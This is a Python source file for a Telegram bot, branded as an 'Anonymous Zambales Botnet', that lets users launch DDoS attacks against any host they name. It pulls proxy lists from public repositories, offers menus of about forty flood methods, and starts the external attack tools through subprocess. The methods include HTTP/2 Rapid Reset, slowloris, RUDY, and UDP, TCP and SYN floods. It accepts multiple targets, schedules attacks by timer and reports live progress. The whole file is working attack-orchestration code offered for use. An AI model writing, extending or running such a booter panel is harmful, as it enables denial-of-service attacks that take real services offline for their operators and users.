#!/usr/bin/env python3
"""
Unified Telegram DDoS Command Handler  ·  v3
- clickable method menus
- writable targets (free-text, multi-target supported)
- auto proxy fetcher (http / socks4 / socks5, cached)
- live attack status (animated edits every 2s)
- scheduled attacks: /in <seconds> <target>
- /status /stop /cancel /kill
- FIX: MessageNotModified, MessageNotFound, Markdown entity errors
- FIX: escape user inputs in Markdown
- FIX: backtick-safe log code fences
"""

import asyncio
import logging
import os
import re
import subprocess
import time
from pathlib import Path

import aiohttp
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.error import BadRequest, RetryAfter
from telegram.ext import (
    Application, CommandHandler, MessageHandler,
    CallbackQueryHandler, ContextTypes, filters,
)
from telegram.helpers import escape_markdown as esc

logging.basicConfig(
    format="%(asctime)s %(levelname)s %(name)s %(message)s",
    level=logging.INFO,
)
log = logging.getLogger("ddosbot")

# ============ CONFIG ============
BOT_TOKEN = os.environ.get("BOT_TOKEN", "PUT-YOUR-TOKEN-HERE")
BASE_DIR  = Path(__file__).parent.resolve()
PROXY_DIR = BASE_DIR / "proxies"
LOG_DIR   = BASE_DIR / "logs"
PROXY_DIR.mkdir(exist_ok=True)
LOG_DIR.mkdir(exist_ok=True)

ALLOWED_IDS = {int(x) for x in os.environ.get("ALLOWED", "").split(",") if x.strip()}

# ============ PROXY SOURCES ============
PROXY_SOURCES = {
    "http": [
        "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/refs/heads/master/http.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    ],
    "socks4": [
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    ],
    "socks5": [
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks5.txt",
    ],
}

# ============ METHOD REGISTRY ============
METHODS = {
    "http1_get":  {"label": "HTTP1 · GET",  "file": "HTTP1.js", "runner": "node",
                   "proxy": "http", "builder": lambda t, d, x: ["GET",  t, x["proxyfile"], str(d), "1", "50"]},
    "http1_post": {"label": "HTTP1 · POST", "file": "HTTP1.js", "runner": "node",
                   "proxy": "http", "builder": lambda t, d, x: ["POST", t, x["proxyfile"], str(d), "1", "50", 'postdata={"x":"1"}']},
    "http2_get":  {"label": "HTTP2 · GET",  "file": "HTTP2.js", "runner": "node",
                   "proxy": "http", "builder": lambda t, d, x: ["GET",  t, x["proxyfile"], str(d), "1", "50"]},
    "http2_post": {"label": "HTTP2 · POST", "file": "HTTP2.js", "runner": "node",
                   "proxy": "http", "builder": lambda t, d, x: ["POST", t, x["proxyfile"], str(d), "1", "50", "postdata={}"]},
    "tornado_get":   {"label": "Tornado · GET (CVE)", "file": "http-tornado.js", "runner": "node",
                      "proxy": "http", "builder": lambda t, d, x: ["GET", t, str(d), "50", "1", x["proxyfile"], "--http", "2", "--reset"]},
    "tornado_post":  {"label": "Tornado · POST (CVE)", "file": "http-tornado.js", "runner": "node",
                      "proxy": "http", "builder": lambda t, d, x: ["POST", t, str(d), "50", "1", x["proxyfile"], "--http", "mix"]},
    "tornado_rapid": {"label": "Tornado · RapidReset", "file": "http-tornado.js", "runner": "node",
                      "proxy": "http", "builder": lambda t, d, x: ["GET", t, str(d), "100", "1", x["proxyfile"], "--reset", "--randpath"]},
    "slayer_httpget":    {"label": "Slayer · httpget",    "file": "slayer", "runner": "native",
                          "proxy": "http", "builder": lambda t, d, x: ["-t", t, "-m", "httpget",   "-d", str(d), "-w", "100", "-p", x["proxyfile"]]},
    "slayer_httppost":   {"label": "Slayer · httppost",   "file": "slayer", "runner": "native",
                          "proxy": "http", "builder": lambda t, d, x: ["-t", t, "-m", "httppost",  "-d", str(d), "-w", "100", "-p", x["proxyfile"]]},
    "slayer_rudy":       {"label": "Slayer · rudy",       "file": "slayer", "runner": "native",
                          "proxy": None,   "builder": lambda t, d, x: ["-t", t, "-m", "rudy",      "-d", str(d), "-w", "200"]},
    "slayer_apiflood":   {"label": "Slayer · apiflood",   "file": "slayer", "runner": "native",
                          "proxy": "http", "builder": lambda t, d, x: ["-t", t, "-m", "apiflood",  "-d", str(d), "-w", "100", "-p", x["proxyfile"]]},
    "slayer_rapid":      {"label": "Slayer · rapidreset", "file": "slayer", "runner": "native",
                          "proxy": None,   "builder": lambda t, d, x: ["-t", t, "-m", "rapidreset","-d", str(d), "-w", "100"]},
    "slayer_wsflood":    {"label": "Slayer · wsflood",    "file": "slayer", "runner": "native",
                          "proxy": "http", "builder": lambda t, d, x: ["-t", t, "-m", "wsflood",   "-d", str(d), "-w", "100", "-p", x["proxyfile"]]},
    "ls_udp_basic":   {"label": "LS · UDP Basic",   "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "udp-basic",   "-threads", "200", "-duration", str(d)]},
    "ls_udp_random":  {"label": "LS · UDP Random",  "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "udp-random",  "-threads", "200", "-duration", str(d), "-size", "1400"]},
    "ls_udp_burst":   {"label": "LS · UDP Burst",   "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "udp-burst",   "-threads", "200", "-duration", str(d)]},
    "ls_tcp_data":    {"label": "LS · TCP Data",    "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "tcp-data",    "-threads", "200", "-duration", str(d)]},
    "ls_tcp_connect": {"label": "LS · TCP Connect", "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "tcp-connect", "-threads", "300", "-duration", str(d)]},
    "ls_tcp_slow":    {"label": "LS · TCP Slow",    "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "tcp-slow",    "-threads", "200", "-duration", str(d)]},
    "ls_http_get":    {"label": "LS · HTTP GET",    "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "http-get",    "-threads", "200", "-duration", str(d)]},
    "ls_http_post":   {"label": "LS · HTTP POST",   "file": "local_stresser", "runner": "native", "proxy": None,
                       "builder": lambda t, d, x: ["-target", x["ip"], "-port", str(x["port"]), "-method", "http-post",   "-threads", "200", "-duration", str(d)]},
    "vortex_home":   {"label": "Vortex · Home",   "file": "adapters/vortex_batch.py", "runner": "py", "proxy": None,   "builder": lambda t, d, x: ["0", t, str(x["port"]), "800", str(d)]},
    "vortex_proxy":  {"label": "Vortex · Proxy",  "file": "adapters/vortex_batch.py", "runner": "py", "proxy": "http", "builder": lambda t, d, x: ["1", t, str(x["port"]), "800", str(d), x["proxyfile"]]},
    "vortex_socks":  {"label": "Vortex · Socks",  "file": "adapters/vortex_batch.py", "runner": "py", "proxy": "socks5", "builder": lambda t, d, x: ["2", t, str(x["port"]), "800", str(d), x["proxyfile"]]},
    "vortex_rawdos": {"label": "Vortex · Raw DoS","file": "adapters/vortex_batch.py", "runner": "py", "proxy": None,   "builder": lambda t, d, x: ["4", t, str(x["port"]), "800", str(d)]},
    "vortex_udp":    {"label": "Vortex · UDP",    "file": "adapters/vortex_batch.py", "runner": "py", "proxy": None,   "builder": lambda t, d, x: ["5", t, str(x["port"]), "800", str(d)]},
    "vortex_syn":    {"label": "Vortex · SYN",    "file": "adapters/vortex_batch.py", "runner": "py", "proxy": None,   "builder": lambda t, d, x: ["6", t, str(x["port"]), "800", str(d)]},
    "booter_udp_plain":  {"label": "Booter · UDP Plain",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["udp_plain_flood",  x["ip"], str(x["port"]), str(d), "1024"]},
    "booter_udp_random": {"label": "Booter · UDP Random", "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["udp_random_flood", x["ip"], str(x["port"]), str(d), "1024"]},
    "booter_udp_burst":  {"label": "Booter · UDP Burst",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["udp_burst_flood",  x["ip"], str(x["port"]), str(d), "1024"]},
    "booter_tcp_syn":    {"label": "Booter · TCP SYN",    "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["tcp_syn_flood_multi", x["ip"], str(x["port"]), str(d), "0"]},
    "booter_tcp_data":   {"label": "Booter · TCP Data",   "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["tcp_data_flood_multi", x["ip"], str(x["port"]), str(d), "1024"]},
    "booter_http_get":   {"label": "Booter · HTTP GET",   "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["http_get_flood", t, str(x["port"]), str(d), "0"]},
    "booter_http_post":  {"label": "Booter · HTTP POST",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["http_post_flood", t, str(x["port"]), str(d), "0"]},
    "booter_slowloris":  {"label": "Booter · Slowloris",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["https_slowloris", t, str(x["port"]), str(d), "0"]},
    "booter_random_ua":  {"label": "Booter · Random UA",  "file": "adapters/booter_batch.py", "runner": "py", "proxy": None,
                          "builder": lambda t, d, x: ["http_random_ua_flood", t, str(x["port"]), str(d), "0"]},
    "booter_proxy":      {"label": "Booter · Proxy Flood","file": "adapters/booter_batch.py", "runner": "py", "proxy": "http",
                          "builder": lambda t, d, x: ["http_proxy_flood", t, str(x["port"]), str(d), "0"]},
}

MENU_GROUPS = {
    "http1":   [k for k in METHODS if k.startswith("http1_")],
    "http2":   [k for k in METHODS if k.startswith("http2_")],
    "tornado": [k for k in METHODS if k.startswith("tornado_")],
    "slayer":  [k for k in METHODS if k.startswith("slayer_")],
    "ls":      [k for k in METHODS if k.startswith("ls_")],
    "vortex":  [k for k in METHODS if k.startswith("vortex_")],
    "booter":  [k for k in METHODS if k.startswith("booter_")],
}

# ============ STATE ============
CHAT_STATE: dict[int, dict] = {}
JOBS: dict[int, list[dict]] = {}
SCHEDULED: dict[int, list[asyncio.Task]] = {}
JOB_COUNTER = 0
PROXY_META: dict[str, dict] = {}

# ============ SAFE EDIT HELPER ============
async def safe_edit(target, text: str, reply_markup=None, parse_mode="Markdown"):
    """
    target can be:
      * a CallbackQuery  -> edits q.message
      * a (chat_id, message_id, bot) tuple
    Handles:
      - MessageNotModified   (silent)
      - MessageNotFound      (re-sends)
      - Markdown parse error (retries without parse_mode)
      - RetryAfter           (sleeps and retries once)
    """
    try:
        if hasattr(target, "edit_message_text"):
            await target.edit_message_text(
                text, parse_mode=parse_mode, reply_markup=reply_markup
            )
        else:
            chat_id, message_id, bot = target
            await bot.edit_message_text(
                text, chat_id=chat_id, message_id=message_id,
                parse_mode=parse_mode, reply_markup=reply_markup,
            )
    except RetryAfter as e:
        await asyncio.sleep(getattr(e, "retry_after", 1))
        await safe_edit(target, text, reply_markup, parse_mode)
    except BadRequest as e:
        s = str(e).lower()
        if "message is not modified" in s:
            return
        if "message to edit not found" in s or "message_id_invalid" in s:
            # Original message gone → send a new one
            if hasattr(target, "message"):
                await target.message.reply_text(
                    text, parse_mode=parse_mode, reply_markup=reply_markup
                )
            else:
                chat_id, _, bot = target
                await bot.send_message(
                    chat_id, text, parse_mode=parse_mode, reply_markup=reply_markup
                )
            return
        if parse_mode and ("can't parse entities" in s or "entity" in s):
            # Markdown broke → fall back to plain text
            await safe_edit(target, text, reply_markup, parse_mode=None)
            return
        raise


# ============ PROXY HELPERS ============
async def fetch_proxies(kind: str, force: bool = False) -> Path:
    path = PROXY_DIR / f"{kind}.txt"
    if not force and path.exists() and (time.time() - path.stat().st_mtime) < 600:
        lines = sum(1 for _ in path.open())
        PROXY_META[kind] = {"mtime": path.stat().st_mtime, "count": lines}
        return path
    seen, lines = set(), []
    timeout = aiohttp.ClientTimeout(total=15)
    async with aiohttp.ClientSession(timeout=timeout) as s:
        for url in PROXY_SOURCES.get(kind, []):
            try:
                async with s.get(url) as r:
                    if r.status != 200:
                        continue
                    text = await r.text()
                    for ln in text.splitlines():
                        ln = ln.strip()
                        if ":" in ln and ln not in seen:
                            seen.add(ln); lines.append(ln)
            except Exception:
                continue
    path.write_text("\n".join(lines))
    PROXY_META[kind] = {"mtime": time.time(), "count": len(lines)}
    return path

def proxy_count(kind: str) -> int:
    p = PROXY_DIR / f"{kind}.txt"
    return sum(1 for _ in p.open()) if p.exists() else 0

# ============ TARGET PARSING ============
def parse_target(text: str) -> dict:
    text = text.strip()
    m = re.match(r"^(https?://)?([\w.\-]+)(?::(\d+))?(/.*)?$", text)
    if not m:
        raise ValueError(f"bad target: {text!r}")
    scheme = m.group(1) or "http://"
    host   = m.group(2)
    port   = int(m.group(3)) if m.group(3) else (443 if scheme.startswith("https") else 80)
    path   = m.group(4) or ""
    return {"url": f"{scheme}{host}{path}", "host": host, "port": port, "ip": host}

# ============ KEYBOARDS ============
def kb_root():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("HTTP/1",        callback_data="menu:http1"),
         InlineKeyboardButton("⚡ HTTP/2",     callback_data="menu:http2")],
        [InlineKeyboardButton("🌀 Tornado",    callback_data="menu:tornado"),
         InlineKeyboardButton("🗡 Slayer",     callback_data="menu:slayer")],
        [InlineKeyboardButton("🏠 local_stresser", callback_data="menu:ls"),
         InlineKeyboardButton("🌪 Vortex",     callback_data="menu:vortex")],
        [InlineKeyboardButton("💣 Booter",     callback_data="menu:booter")],
        [InlineKeyboardButton("▶️ START",      callback_data="run"),
         InlineKeyboardButton("🛑 STOP ALL",   callback_data="stop_all")],
        [InlineKeyboardButton("📊 Status",     callback_data="status"),
         InlineKeyboardButton("📥 Fetch Proxies", callback_data="fetch")],
        [InlineKeyboardButton("⏱ Duration",   callback_data="set:duration"),
         InlineKeyboardButton("👥 Threads",    callback_data="set:threads")],
    ])

def kb_menu(keys: list[str]):
    rows = []
    for i in range(0, len(keys), 2):
        rows.append([
            InlineKeyboardButton(METHODS[k]["label"], callback_data=f"pick:{k}")
            for k in keys[i:i + 2]
        ])
    rows.append([InlineKeyboardButton("⬅️ Back", callback_data="menu:root")])
    return InlineKeyboardMarkup(rows)

# ============ JOB MANAGEMENT ============
async def spawn_job(chat_id: int, target: str, method_key: str, duration: int):
    global JOB_COUNTER
    m = METHODS[method_key]
    file = BASE_DIR / m["file"]
    if not file.exists():
        raise FileNotFoundError(f"missing {m['file']}")

    proxyfile = ""
    if m["proxy"]:
        p = await fetch_proxies(m["proxy"])
        proxyfile = str(p)
        if proxy_count(m["proxy"]) == 0:
            raise RuntimeError(f"no {m['proxy']} proxies")

    target_info = parse_target(target)
    extra = {"proxyfile": proxyfile, "ip": target_info["ip"], "port": target_info["port"]}
    args  = m["builder"](target_info["url"], duration, extra)

    if   m["runner"] == "node":   cmd = ["node", str(file)] + args
    elif m["runner"] == "native": cmd = [str(file)] + args
    elif m["runner"] == "py":     cmd = ["python3", str(file)] + [str(a) for a in args]
    else:
        raise ValueError(f"bad runner: {m['runner']}")

    JOB_COUNTER += 1
    jid = JOB_COUNTER
    log_path = LOG_DIR / f"job_{jid}_{chat_id}.log"

    proc = subprocess.Popen(
        cmd, cwd=str(BASE_DIR),
        stdout=open(log_path, "w"), stderr=subprocess.STDOUT,
        text=True, bufsize=1,
    )

    job = {
        "id": jid, "chat_id": chat_id, "method": method_key, "label": m["label"],
        "target": target, "duration": duration, "started": time.time(),
        "proc": proc, "log": log_path, "proxy": m["proxy"],
        "proxy_count": proxy_count(m["proxy"]) if m["proxy"] else 0,
    }
    JOBS.setdefault(chat_id, []).append(job)
    return job

def job_tail(path: Path, n: int = 8) -> str:
    try:
        lines = path.read_text(errors="ignore").splitlines()
        tail = "\n".join(lines[-n:]) or "(no output)"
        # backticks inside a ``` fence break Markdown — strip them
        return tail.replace("`", "'")
    except Exception:
        return "(no log)"

def status_text(chat_id: int) -> str:
    ST = CHAT_STATE.get(chat_id, {})
    jobs = [j for j in JOBS.get(chat_id, []) if j["proc"].poll() is None]
    target = esc(str(ST.get("target", "❌")))
    method = esc(str(ST.get("method_label", ST.get("method", "❌"))))
    lines = [
        f"🎯 Target: `{target}`",
        f"⏱ Duration: `{ST.get('duration', 30)}s`",
        f"👥 Threads: `{ST.get('threads', 100)}`",
        f"🛠 Method: *{method}*",
        "",
    ]
    if not jobs:
        lines.append("💤 No active jobs.")
    else:
        for j in jobs:
            t = time.time() - j["started"]
            progress = min(99, int(100 * t / max(1, j["duration"])))
            bar = "█" * (progress // 10) + "░" * (10 - progress // 10)
            jlabel = esc(str(j["label"]))
            jname  = esc(str(j["log"].name))
            lines.append(
                f"▸ *{jlabel}* — job #{j['id']}\n"
                f"  {bar} {progress}%  ({t:.0f}s / {j['duration']}s)\n"
                f"  logs: `{jname}`"
            )
    return "\n".join(lines)

# ============ LIVE STATUS LOOP ============
async def live_status(ctx: ContextTypes.DEFAULT_TYPE, chat_id: int, message_id: int, job: dict):
    start = job["started"]
    end = start + job["duration"] + 60
    while True:
        await asyncio.sleep(2)
        proc = job["proc"]
        elapsed = time.time() - start
        if proc.poll() is not None:
            break
        if time.time() > end:
            break
        pct = min(99, int(100 * elapsed / max(1, job["duration"])))
        bar = "█" * (pct // 10) + "░" * (10 - pct // 10)
        tail = job_tail(job["log"])
        label = esc(str(job["label"]))
        target = esc(str(job["target"]))
        text = (
            f"⏳ *RUNNING* — job #{job['id']}\n"
            f"🗡 Method: *{label}*\n"
            f"🎯 Target: `{target}`\n"
            f"{bar} {pct}%   ⏱ {elapsed:.0f}s / {job['duration']}s\n"
            f"🟢 PID `{proc.pid}`\n"
            f"```\n{tail}\n```"
        )
        await safe_edit((chat_id, message_id, ctx.bot), text)

    proc = job["proc"]
    rc = proc.poll()
    elapsed = time.time() - start
    tail = job_tail(job["log"], 12)
    label = esc(str(job["label"]))
    target = esc(str(job["target"]))
    text = (
        f"✅ *FINISHED* — job #{job['id']}\n"
        f"🗡 Method: *{label}*\n"
        f"🎯 Target: `{target}`\n"
        f"⏱ Ran for {elapsed:.1f}s   ·   exit `{rc}`\n"
        f"```\n{tail}\n```"
    )
    await safe_edit((chat_id, message_id, ctx.bot), text)

# ============ AUTH DECORATOR ============
def authorized(func):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        cid = update.effective_chat.id
        if ALLOWED_IDS and cid not in ALLOWED_IDS:
            if update.message:
                await update.message.reply_text("🚫 Not authorized")
            elif update.callback_query:
                await update.callback_query.answer("🚫 Not authorized", show_alert=True)
            return
        return await func(update, ctx)
    return wrapper

# ============ COMMAND HANDLERS ============
@authorized
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})
    await update.message.reply_text(
        "🤖 *ANONYMOUS ZAMBALES BOTNET v3*\n\n"
        "• Send *any text* = target (`example.com` / `1.2.3.4:8080`)\n"
        "• *Multiple targets* separated by comma: `a.com,b.com,c.com`\n"
        "• Choose a method from the menu — clickable\n"
        "• Press ▶️ *START* to launch\n"
        "• *Scheduled*: `/in 60 example.com` runs in 60s\n"
        "• `/status` `/stop` `/cancel` `/kill` `/help`",
        parse_mode="Markdown", reply_markup=kb_root(),
    )

@authorized
async def cmd_help(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "*Commands*\n"
        "`/start` — main menu\n"
        "`/status` — live status\n"
        "`/stop` — stop all jobs in this chat\n"
        "`/cancel` — cancel pending scheduled jobs\n"
        "`/kill <job_id>` — kill a specific job\n"
        "`/in <seconds> <target>` — schedule attack\n"
        "Send any text = set target.\n"
        "Multiple targets separated by `,`.",
        parse_mode="Markdown",
    )

@authorized
async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    await update.message.reply_text(
        status_text(cid), parse_mode="Markdown", reply_markup=kb_root()
    )

@authorized
async def cmd_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    jobs = JOBS.get(cid, [])
    killed = 0
    for j in jobs:
        if j["proc"].poll() is None:
            try:
                j["proc"].terminate()
                killed += 1
            except Exception:
                pass
    for task in SCHEDULED.pop(cid, []):
        task.cancel()
    await update.message.reply_text(f"🛑 Stopped {killed} job(s) and cleared scheduler.")

@authorized
async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    tasks = SCHEDULED.pop(cid, [])
    for t in tasks:
        t.cancel()
    await update.message.reply_text(f"🚫 Cancelled {len(tasks)} scheduled job(s).")

@authorized
async def cmd_kill(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    if not ctx.args:
        await update.message.reply_text("Usage: `/kill <job_id>`", parse_mode="Markdown")
        return
    try:
        jid = int(ctx.args[0])
    except ValueError:
        await update.message.reply_text("job_id must be an integer"); return
    for j in JOBS.get(cid, []):
        if j["id"] == jid and j["proc"].poll() is None:
            j["proc"].terminate()
            await update.message.reply_text(f"💀 Killed job #{jid}")
            return
    await update.message.reply_text(f"No running job #{jid}")

@authorized
async def cmd_in(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    if len(ctx.args) < 2:
        await update.message.reply_text(
            "Usage: `/in <seconds> <target>`", parse_mode="Markdown"
        )
        return
    try:
        delay = int(ctx.args[0])
    except ValueError:
        await update.message.reply_text("seconds must be integer"); return
    target = " ".join(ctx.args[1:])
    ST = CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})
    if "method" not in ST:
        await update.message.reply_text("⚠️ Choose a method first from the menu.")
        return
    label = esc(str(ST.get("method_label", ST["method"])))
    await update.message.reply_text(
        f"⏱ Scheduled *{label}* on `{esc(target)}` in {delay}s",
        parse_mode="Markdown",
    )
    async def _fire():
        try:
            await asyncio.sleep(delay)
            await _launch_for_chat(ctx.bot, cid, target)
        except asyncio.CancelledError:
            pass
    SCHEDULED.setdefault(cid, []).append(asyncio.create_task(_fire()))

# ============ LAUNCH HELPER ============
async def _launch_for_chat(bot, chat_id: int, target: str):
    ST = CHAT_STATE.get(chat_id, {})
    method = ST.get("method")
    if not method:
        await bot.send_message(chat_id, "⚠️ No method selected.")
        return
    duration = int(ST.get("duration", 30))
    try:
        job = await spawn_job(chat_id, target, method, duration)
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Launch failed: `{esc(str(e))}`", parse_mode="Markdown")
        return
    msg = await bot.send_message(
        chat_id,
        status_text(chat_id), parse_mode="Markdown", reply_markup=kb_root(),
    )
    asyncio.create_task(live_status(
        type("Ctx", (), {"bot": bot})(), chat_id, msg.message_id, job
    ))

# ============ TEXT HANDLER (target) ============
@authorized
async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    text = update.message.text.strip()
    targets = [t.strip() for t in text.split(",") if t.strip()]
    valid = []
    for t in targets:
        try:
            parse_target(t)
            valid.append(t)
        except ValueError:
            continue
    if not valid:
        await update.message.reply_text(
            "❌ Invalid target. Send something like `example.com` or `1.2.3.4:8080`.",
            parse_mode="Markdown",
        )
        return
    ST = CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})
    ST["target"] = ", ".join(valid)
    ST["targets"] = valid
    await update.message.reply_text(
        f"🎯 Target set: `{esc(ST['target'])}`\n\nNow pick a method or press ▶️ START.",
        parse_mode="Markdown", reply_markup=kb_root(),
    )

# ============ CALLBACK HANDLER ============
@authorized
async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    cid = q.message.chat.id
    data = q.data or ""

    # ---- menu navigation ----
    if data.startswith("menu:"):
        group = data.split(":", 1)[1]
        if group == "root":
            await safe_edit(q, "🤖 *Main Menu*", reply_markup=kb_root())
        elif group in MENU_GROUPS:
            await safe_edit(
                q,
                f"📂 *{esc(group)}* — pick a method:",
                reply_markup=kb_menu(MENU_GROUPS[group]),
            )
        else:
            await q.answer("unknown menu", show_alert=True)
        return

    # ---- pick method ----
    if data.startswith("pick:"):
        key = data.split(":", 1)[1]
        if key not in METHODS:
            await safe_edit(q, f"❓ Unknown method `{esc(key)}`")
            return
        ST = CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})
        ST["method"] = key
        ST["method_label"] = METHODS[key]["label"]
        await safe_edit(q, status_text(cid), reply_markup=kb_root())
        return

    # ---- run ----
    if data == "run":
        ST = CHAT_STATE.get(cid, {})
        if not ST.get("method"):
            await q.answer("Pick a method first", show_alert=True); return
        targets = ST.get("targets") or ([ST["target"]] if ST.get("target") else [])
        if not targets:
            await q.answer("Set a target first (send text)", show_alert=True); return
        await safe_edit(q, status_text(cid), reply_markup=kb_root())
        for t in targets:
            await _launch_for_chat(ctx.bot, cid, t)
        return

    # ---- stop all ----
    if data == "stop_all":
        killed = 0
        for j in JOBS.get(cid, []):
            if j["proc"].poll() is None:
                try:
                    j["proc"].terminate(); killed += 1
                except Exception:
                    pass
        await q.answer(f"Stopped {killed}", show_alert=True)
        await safe_edit(q, status_text(cid), reply_markup=kb_root())
        return

    # ---- status ----
    if data == "status":
        await safe_edit(q, status_text(cid), reply_markup=kb_root())
        return

    # ---- fetch proxies ----
    if data == "fetch":
        await q.answer("Fetching proxies…")
        results = []
        for kind in ("http", "socks4", "socks5"):
            try:
                await fetch_proxies(kind, force=True)
                results.append(f"`{kind}`: {proxy_count(kind)}")
            except Exception as e:
                results.append(f"`{kind}`: ❌ {esc(str(e))}")
        await safe_edit(
            q,
            "📥 *Proxies refreshed*\n" + "\n".join(results),
            reply_markup=kb_root(),
        )
        return

    # ---- set:duration / set:threads ----
    if data.startswith("set:"):
        field = data.split(":", 1)[1]
        ST = CHAT_STATE.setdefault(cid, {"duration": 30, "threads": 100})
        if field == "duration":
            ST["awaiting"] = "duration"
            await safe_edit(q, "⏱ Send the new *duration* in seconds (e.g. `60`).")
        elif field == "threads":
            ST["awaiting"] = "threads"
            await safe_edit(q, "👥 Send the new *threads* count (e.g. `200`).")
        return

    # ---- fallback ----
    await safe_edit(q, f"❓ Unknown action: `{esc(data)}`", reply_markup=kb_root())

# ============ AWAITING INPUT HOLDER ============
async def on_text_dispatch(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    cid = update.effective_chat.id
    ST = CHAT_STATE.get(cid, {})
    if ST.get("awaiting"):
        field = ST["awaiting"]
        try:
            val = int(update.message.text.strip())
            if val <= 0:
                raise ValueError
        except ValueError:
            await update.message.reply_text("❌ Must be a positive integer.")
            return
        ST[field] = val
        ST.pop("awaiting", None)
        await update.message.reply_text(
            status_text(cid), parse_mode="Markdown", reply_markup=kb_root()
        )
        return
    await on_text(update, ctx)

# ============ ERROR HANDLER ============
async def on_error(update: object, ctx: ContextTypes.DEFAULT_TYPE):
    log.exception("Handler error", exc_info=ctx.error)

# ============ MAIN ============
def main():
    if not BOT_TOKEN or BOT_TOKEN == "PUT-YOUR-TOKEN-HERE":
        raise SystemExit("Set BOT_TOKEN env var")

    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("kill", cmd_kill))
    app.add_handler(CommandHandler("in", cmd_in))

    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text_dispatch))

    app.add_error_handler(on_error)

    log.info("Bot starting…")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
